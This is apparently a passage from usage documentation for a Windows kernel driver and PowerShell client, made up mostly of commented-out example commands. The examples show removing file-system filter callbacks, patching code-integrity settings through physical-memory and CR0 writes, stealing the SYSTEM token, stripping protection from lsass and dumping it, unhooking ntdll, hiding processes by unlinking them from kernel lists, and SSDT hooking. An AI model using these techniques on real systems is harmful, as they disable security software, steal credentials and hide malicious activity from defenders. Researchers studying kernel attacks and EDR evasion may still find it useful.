    # Enum Callbacks
    # Enum-Callback -Handle $hFile -Type Registry | Format-Table -AutoSize
    # $Callbacks = Enum-FltMgrCallbacks -Handle $hFile -IncludeFilterOps #-StepDebug

    # Enum-FltMgrCallbacks -Handle $hFile -IncludeFilterOps #-StepDebug

    <#
    $Callbacks | Group-Object Frame, Filter, Instance, Scope, Slot, Flags, Callback, Module |
        ForEach-Object {
            $g = $_.Group[0]
            [PSCustomObject]@{
                Instances = $_.Count; Frame = $g.Frame; Filter = $g.Filter
                Scope = $g.Scope; Volume = $g.Volume; Slot = $g.Slot
                Flags = $g.Flags; Callback = $g.Callback; Instance = $g.Instance
                Module = $g.Module
            }
        } | Sort-Object Frame, Filter, Scope, Slot |
            Format-Table Instances, Frame, Filter, Scope, Volume, Slot, Flags, Callback, Instance, Module -AutoSize
    #>

    <#
    Remove-FltCallback `
        -Handle $hFile `
        -FilterName 'cmdguard' `
        -Method All
    #>

    # self-mapped PTE walk
    Resolve-VaToPa -Handle $hFile -Va $ntBase #-Log
    # SuperFetch Reverse walk
    Resolve-KernelPhysicalAddress -Handle $hFile -TargetVA $ntBase #-Mode Kernel
    # Cr3 Page Table Walk
    Resolve-PageTableWalk -Handle $hFile -VA64 ([Int64]$ntBase) -ProcessID 4 | select -ExpandProperty PhysicalAddress
    # MmGetPhysicalAddress Api
    Convert-VirtualToPhysicalAddress -Handle $hFile -VirtualAddress $ntBase  | select -ExpandProperty PhysicalAddress

    # Write Section, Even for read only section
    # Can cause bsod, use with caution
    # Map-KernelAddress {Bind} / Set-PageBits
    # Write-KernelViaMdl / Write-KernelViaCr0
    # Write-PhysicalMemory // Not bad way at all

    # Bind Kernel Address to user
    #[Int64]$TargetVA = (Get-NtBuildNumber).VA
    #$BindRet = Map-KernelAddress -Handle $hFile -TargetVA $TargetVA #-Kernel -TargetPid ?
    #[Marshal]::ReadInt16($BindRet.Pointer)
    # Now Read/write VA. ! 
    #UnMap-KernelAddress -BindResult $BindRet

    # Page Pte Set / Info
    #$TargetVA = [Int64](Get-gCiOptionsAddress)
    #Test-PageBits -Handle $hFile -Execute
    #Set-PageBits  -Handle $hFile -VA $TargetVA -ProcessId 4 -Access ([PageAccess]::RWX)
    #Get-PageBits  -Handle $hFile -VA64 $TargetVA -ProcessId 4 | Format-List
    # Now Read/write VA. ! 

    # P/A Write 
    # $TargetVA = [Int64]($CiBase + $CiRVA)
    # $Data     = ([Byte[]][System.BitConverter]::GetBytes([Int32]2))
    # $PA       = Resolve-VaToPa -Handle $hFile -Va $TargetVA
    # Write-PhysicalMemory -Handle $hFile -PhysicalAddress $PA -Bytes $Data

    # Write Kernel ViaMdl
    # $TargetVA = [Int64]($CiBase + $CiRVA)
    # Write-KernelViaMdl -Handle $hFile -TargetVA $TargetVA -Data ([Byte[]][System.BitConverter]::GetBytes([Int32]5))
    # Write-KernelViaMdlProtect -Handle $hFile -TargetVA $TargetVA -Data ([Byte[]][System.BitConverter]::GetBytes([Int32]3))
    # Invoke-VARead -Handle $hFile -VA $TargetVA -AsInt

    # Write Kernel Via Cr0 Mode
    # $TargetVA = [Int64]($CiBase + $CiRVA)
    # Write-KernelViaCr0 -Handle $hFile -TargetVA $TargetVA -Bytes ([Byte[]][System.BitConverter]::GetBytes([Int32]2))
    # Invoke-VARead -Handle $hFile -VA $TargetVA -BlockSize 4

    # Invoke-AtomicPatch
    # $cur = Invoke-VARead -Handle $h -Address $addr -Size 8
    # $old = [BitConverter]::ToInt64($cur, 0)
    # $result = Invoke-AtomicPatch -Handle $h -TargetVA $addr -Expected $old -New 0x9090909090909090
    # if ($result.Success) { "Patched!" }

    # Read kernel VA & map PA -> user VA
    # $ntVA = [Int64](Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe').ImageBase
    # $pa   = (Convert-VirtualToPhysicalAddress -Handle $hFile -VirtualAddress $ntVA).PhysicalAddress
    # $view = Map-PhysicalMemoryView -Handle $hFile -PhysicalAddress ([Int64]$pa) -Size 4096
    # Unmap-PhysicalMemoryView -Handle $hFile -MappedUserAddress $view.MappedUserAddress

    # Execute arbitrary kernel function via APC injection
    <#
    $ProcID = Start-Process Notepad -PassThru | select -ExpandProperty Id
    $FuncVA = $ntBase + [Int64](Resolve-SymbolRva -FunctionName 'PsTerminateProcess')
    $eProc  = Get-ProcessEprocess -Handle $hFile -ProcessId $ProcID | select -ExpandProperty EprocessAddress
    $Params = $([Int64]$eProc, 0L)
    Inject-ThreadApc -Handle $hFile -ProcessId $ProcID -FunctionVA $FuncVA -Args $Params
    #>

    # >>>>>>>>>> 

    # Now you god. System Token, System/TI Token Hijack
    # Set-ProcessToken -Handle $hFile -SourcePid 4 -TargetPid $PID

    # Set SeTcbPrivilege for current Process
    # Set-ProcessPrivileges -Handle $hFile -ProcessId $PID -Action Enable -PrivilegeName "SeTcbPrivilege" | Format-Table -AutoSize

    # Set WinTcb, PP, to open System Process
    # Set-ProcessProtection -Handle $hFile -ProcessId $PID -Signer WinTcb -Type PP

    # <<<<<<<<<<

    # Dump Loaded Process or A Module
    <#
    $ProcID   = (Get-Process -Name lsass).ID
    $ProcSign = Get-ProcessProtection -Handle $hFile -ProcessId $ProcID
    Set-ProcessProtection -Handle $hFile -ProcessId $ProcID -Signer None -Type None -NoLog | Out-Null
    #Resolve-ProcessDump-ProcessId $ProcID -OutPath "C:\Users\Administrator\Desktop\lsass_modules" -DumpAll
    #Resolve-ProcessDump -ProcessId $ProcID -OutPath "C:\Users\Administrator\Desktop\lsasrv_unpacked.dll" -ModuleName lsasrv.dll
    Set-ProcessProtection -Handle $hFile -ProcessId $ProcID -Signer $ProcSign.Signer -Type $ProcSign.Type -NoLog | Out-Null
    #>

    # Unhook Process Ntdll calls
    # Invoke-UnhookProcess -Handle $hFile -ProcessId $PID

    # Read process / VA / PA / page-table walk
    # $pt = Resolve-PageTableWalk -Handle $hFile -VA64 ([Int64]$TargetVA) -ProcessID $PID
    # (Read-PhysicalMemory -Handle $hFile -PhysicalAddress ([Int64]$pt.PhysicalAddress) -Size 8 -CacheType Cached).Bytes

    # Unhook Notepad process from ActiveList
    <#
    $ProcObj = Start-Process -FilePath Notepad -WindowStyle Normal -PassThru
    $ProcID  = $ProcObj.ID
    $hProc   = $ProcObj.Handle
    Start-Sleep -Milliseconds 500

    Unhook-ProcessTarget -Handle $hFile -TargetPid $ProcID -ActiveProcessLinksOffset $linksOff | Out-Null
    $ProcList = @((Get-ProcessList -Handle $hFile -Source ActiveLinks).Processes | Where-Object PID -eq $ProcID)
    "Is Process Exist  Status : {0}" -f ($ProcList.Count -gt 0)

    # Nt call vs User call, 0 True vs 0 False
    $ProcGone = (Invoke-NtCall `
        -Dll ntdll.dll `
        -Function ZwTerminateProcess `
        -Values @($hProc, 0L) `
        -Return Int32) -ge 0
    "Process Terminate Status : {0}" -f $ProcGone
    #>

    # Terminate test Notepad process via PsTerminateProcess
    <#
    $psRva  = Resolve-SymbolRva -FunctionName PsTerminateProcess
    $ntBase = (Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe').ImageBase
    $proc   = Start-Process -FilePath Notepad -WindowStyle Normal -PassThru
    $eProc  = (Get-ProcessEprocess -Handle $hFile -ProcessId $proc.Id).EprocessAddress
    if ($ntBase -ne 0 -and $eProc -ne 0) {
      $funcVA  = [Int64]$ntBase + [Int64]$psRva
      $callRes = Invoke-KernelFunctionAtVa -Handle $hFile -FunctionVA $funcVA -Args @([Int64]$eProc, 0L)
      Write-Host ("  [+] Call VA        : Ret 0x{0:X} | {1}" -f $callRes.ReturnValue, $callRes.Status.NTSTATUS)
    }
    #>

    # Terminate test Notepad process via SsdtHook
    <#
    $ProcID = Start-Process -FilePath Notepad -WindowStyle Normal -PassThru |
        Select-Object -ExpandProperty Id
    $eProc = Get-ProcessEprocess -Handle $hFile -ProcessId $ProcID |
        Select-Object -ExpandProperty EprocessAddress
    $ctx = Set-SsdtHook -Handle $hFile `
        -Hook "NtCreateProfile" `
        -FuncName PsTerminateProcess `
        -Resolve Symbol `
        -Index 2
    Invoke-NtCall `
        -Dll ntdll.dll `
        -Function NtCreateProfile `
        -Values @($eProc, 0L) `
        -Return Int64
    Set-SsdtHook -Remove -Context $ctx
    #>

    # Get-ProcessList  -Handle $hFile -Source CsrList | select -ExpandProperty Processes
    # Get-EprocessInfo -Handle $hFile -ProcessId $PID

    # Get Thread Info For Specific Process
    # Get-ThreadInfo -Handle $hFile -ProcessID $PID -Format

    # Enum-ProcessHandles -Handle $hFile -ProcessId $Pid `
    #    -IncludeObjectInfo -IncludeBodyFields |
    #    Format-Table Handle, Type, Refs, Status, Detail -AutoSize
}
finally {
  Release-IntPtr $hFile -Method NtHandle
}
```

### Unload
```cmd
sc stop KernelHelper
sc delete KernelHelper
```

---

## Notes

- **EPROCESS CR3 offset:** `DirectoryTableBase` at `+0x28` — standard across x64 Windows 10/11
- **Struct alignment:** `#pragma pack(push, 8)` in `Shared.h` — match in any C/C++/C# client
- **Pool tracking:** All `IOCTL_ALLOC_POOL` allocations are tracked in a kernel linked list and freed automatically in `DriverUnload`
- **PS_PROTECTION offsets:** Derived from public PDB symbols — verify against your build's `ntoskrnl.pdb` if using an unlisted build number
